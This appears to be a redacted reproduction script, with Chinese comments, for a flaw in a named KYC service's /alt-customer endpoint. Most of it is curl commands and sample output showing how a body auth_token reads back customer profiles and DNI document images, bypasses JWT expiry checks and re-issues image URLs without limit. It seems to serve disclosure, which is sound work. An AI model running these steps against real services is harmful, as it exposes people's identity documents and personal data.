# Tecalis ms-kyc /alt-customer — 凭 body.auth_token 回读 KYC 档案与 DNI 影像
# 复现环境：ARTEX 执行机 -> 公网 https://ms-kyc.identity.tecalis.com（无需西班牙出口）
# 客户 PII 与签名 URL 一律脱敏

TOKEN='<REDACTED: 约572字符 auth_token>'
BASE='https://ms-kyc.identity.tecalis.com'
CURL="curl -sS --noproxy '*'"

# --- 1) 回读完整客户档案 + 影像预签名 URL -------------------------------
$CURL -i "$BASE/alt-customer" \
  -H 'Content-Type: application/json' \
  --data "{\"auth_token\":\"$TOKEN\"}" -o alt.out -D alt.hdr
head -1 alt.hdr ; wc -c alt.out
# 200 OK / ~1721B
# {"code":200,"data":{
#   "customer":{"identifier":"<REDACTED>","n1":"<REDACTED>","sn1":"<REDACTED>",
#               "doc_type":"DNI","exp_*":"2031-06-02",
#               "address":{"direction":"<REDACTED>","location":"<REDACTED>","province":"<REDACTED>"}},
#   "images":{"ReadMrz":["https://storage.googleapis.com/<bucket>/<path>/ReadMrz/<file>.jpg?...&Signature=..."]},
#   "op_uuid":"<uuid>"}}

URL=$(python3 -c 'import json,sys;print(json.load(open("alt.out"))["data"]["images"]["ReadMrz"][0])')

# --- 2) 下载证件 MRZ 影像（阳性对照：与上传原件同哈希）------------------
$CURL -o readmrz.jpg -D img.hdr "$URL"
file readmrz.jpg            # JPEG image data, JFIF standard 1.01, 473x301
sha256sum readmrz.jpg       # 应与上传原件一致

# --- 3) 对照：正常通道校验 jwt 有效期，/alt-customer 不校验 --------------
$CURL -i "$BASE/validation" \
  -H "Authorization: Bearer <该会话 jwt（已过期）>" \
  -H 'Content-Type: application/json' \
  --data '{"method":"ReadMrz","img":"x"}'
# 400 {"code":400,"message":"Expired token"}      <-- 正常通道拒绝
# 同时重跑第 1 步：仍 200 并换发新签名 URL          <-- 读通道放行

# --- 4) 旧签名 URL 过期后可由同一 token 无限续签 ------------------------
$CURL -i "$URL"
# 400 <Error><Code>ExpiredToken</Code><Details>Request signature expired at: ...</Details></Error>
$CURL -s "$BASE/alt-customer" -H 'Content-Type: application/json' \
      --data "{\"auth_token\":\"$TOKEN\"}" > alt2.out
URL2=$(python3 -c 'import json;print(json.load(open("alt2.out"))["data"]["images"]["ReadMrz"][0])')
$CURL -o readmrz2.jpg "$URL2" && sha256sum readmrz2.jpg   # 200，同 sha256

# --- 5) 鉴权载体与越权边界 ---------------------------------------------
# 仅 body.auth_token 生效；以下全部 200 / 21B {"msg":"Token error"}：
#   Authorization: Bearer <token> / X-Api-Key: <token> /
#   {"apiKey":...} / {"jwt":...} / {"token":...}
# 附加 op_uuid / uuid / _id / identifier 均被忽略 -> 恒返回 token 绑定的同一客户
$CURL -s "$BASE/alt-customer" -H 'Content-Type: application/json' \
      --data "{\"auth_token\":\"$TOKEN\",\"op_uuid\":\"00000000-0000-0000-0000-000000000000\"}"